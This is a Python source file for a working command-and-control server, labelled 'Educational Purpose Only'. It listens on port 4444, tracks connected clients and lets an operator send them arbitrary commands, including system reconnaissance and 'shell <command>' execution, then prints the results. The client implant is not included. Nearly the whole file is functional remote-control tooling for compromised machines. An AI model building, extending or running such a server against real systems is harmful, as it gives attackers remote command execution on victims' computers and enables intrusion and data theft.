#!/usr/bin/env python3
"""
Simple C2 Server - Terminal Version
No external dependencies required!
"""

import socket
import threading
import json
import os
import subprocess
from datetime import datetime

class SimpleC2Server:
    def __init__(self, host='0.0.0.0', port=4444):
        self.host = host
        self.port = port
        self.clients = {}
        self.running = True
        
    def start_server(self):
        """Start the C2 server"""
        try:
            self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server.bind((self.host, self.port))
            self.server.listen(5)
            
            print(f"""
    ╔══════════════════════════════════════════════╗
    ║           SIMPLE C2 SERVER (TERMINAL)        ║
    ║           Educational Purpose Only           ║
    ╚══════════════════════════════════════════════╝
    
[+] Server started on {self.host}:{self.port}
[+] Waiting for client connections...
[+] Commands: 'help' for help, 'list' for clients, 'exit' to quit
            """)
            
            self.accept_connections()
            
        except Exception as e:
            print(f"[-] Failed to start server: {e}")
    
    def accept_connections(self):
        """Accept incoming client connections"""
        while self.running:
            try:
                client_socket, client_address = self.server.accept()
                client_id = f"{client_address[0]}:{client_address[1]}"
                
                print(f"[+] New connection from {client_id}")
                
                # Store client info
                self.clients[client_id] = {
                    'socket': client_socket,
                    'address': client_address,
                    'connected_at': datetime.now().strftime("%H:%M:%S")
                }
                
                # Handle client in separate thread
                client_thread = threading.Thread(
                    target=self.handle_client,
                    args=(client_socket, client_id)
                )
                client_thread.daemon = True
                client_thread.start()
                
            except Exception as e:
                if self.running:
                    print(f"[-] Connection error: {e}")
    
    def handle_client(self, client_socket, client_id):
        """Handle communication with a connected client"""
        try:
            # Send welcome message
            welcome_msg = {
                'type': 'system',
                'message': 'Connected to C2 Server',
                'timestamp': datetime.now().isoformat()
            }
            self.send_json(client_socket, welcome_msg)
            
            # Main command loop
            while self.running:
                # Show client list
                self.show_client_status()
                
                # Get command from operator
                command = input(f"\nC2@{client_id}> ").strip()
                
                if command.lower() in ['exit', 'quit']:
                    break
                elif command.lower() == 'help':
                    self.show_help()
                    continue
                elif command.lower() == 'list':
                    continue  # Already shown above
                elif command.lower() == 'clear':
                    os.system('clear')
                    continue
                    
                # Send command to client
                if command:
                    cmd_msg = {
                        'type': 'command',
                        'command': command,
                        'timestamp': datetime.now().isoformat()
                    }
                    self.send_json(client_socket, cmd_msg)
                    
                    # Wait for response
                    response = self.receive_json(client_socket)
                    if response:
                        self.display_response(response, client_id)
                        
        except Exception as e:
            print(f"[-] Client {client_id} disconnected: {e}")
        finally:
            client_socket.close()
            if client_id in self.clients:
                del self.clients[client_id]
            print(f"[-] Client {client_id} removed")
    
    def show_client_status(self):
        """Show connected clients"""
        print(f"\n{'='*60}")
        print("CONNECTED CLIENTS:")
        if self.clients:
            for client_id, info in self.clients.items():
                print(f"  🔗 {client_id} - Since: {info['connected_at']}")
        else:
            print("  No clients connected")
        print(f"{'='*60}")
    
    def send_json(self, sock, data):
        """Send JSON data over socket"""
        try:
            json_data = json.dumps(data).encode('utf-8')
            sock.send(len(json_data).to_bytes(4, byteorder='big'))
            sock.send(json_data)
        except Exception as e:
            print(f"[-] Send error: {e}")
    
    def receive_json(self, sock):
        """Receive JSON data from socket"""
        try:
            # Get data length
            length_data = sock.recv(4)
            if not length_data:
                return None
                
            data_length = int.from_bytes(length_data, byteorder='big')
            
            # Receive actual data
            chunks = []
            bytes_received = 0
            while bytes_received < data_length:
                chunk = sock.recv(min(4096, data_length - bytes_received))
                if not chunk:
                    return None
                chunks.append(chunk)
                bytes_received += len(chunk)
                
            json_data = b''.join(chunks).decode('utf-8')
            return json.loads(json_data)
            
        except Exception as e:
            print(f"[-] Receive error: {e}")
            return None
    
    def display_response(self, response, client_id):
        """Display response from client"""
        print(f"\n🎯 [Response from {client_id}]")
        print("─" * 50)
        
        if response.get('type') == 'command_result':
            print(response.get('output', 'No output'))
        elif response.get('type') == 'error':
            print(f"❌ ERROR: {response.get('message', 'Unknown error')}")
        elif response.get('type') == 'system':
            print(f"ℹ️  SYSTEM: {response.get('message', '')}")
        
        print("─" * 50)
    
    def show_help(self):
        """Display available commands"""
        help_text = """
🛠️  AVAILABLE COMMANDS:

📊 Management:
  help                    Show this help message
  list                    List connected clients  
  clear                   Clear terminal
  exit/quit               Disconnect from current client

💻 Client Commands:
  systeminfo              Get detailed system information
  whoami                  Get current user context
  pwd                     Print working directory
  ls [directory]          List directory contents
  ps                      List running processes
  shell <command>         Execute shell command
  ifconfig/ipconfig       Network interface information
  uname -a                System kernel information

🎯 Example:
  C2@127.0.0.1:12345> systeminfo
  C2@127.0.0.1:12345> shell whoami
  C2@127.0.0.1:12345> ls /tmp
        """
        print(help_text)

def main():
    server = SimpleC2Server()
    try:
        server.start_server()
    except KeyboardInterrupt:
        print("\n[!] Server shutdown requested")
        server.running = False
        if hasattr(server, 'server'):
            server.server.close()

if __name__ == "__main__":
    main()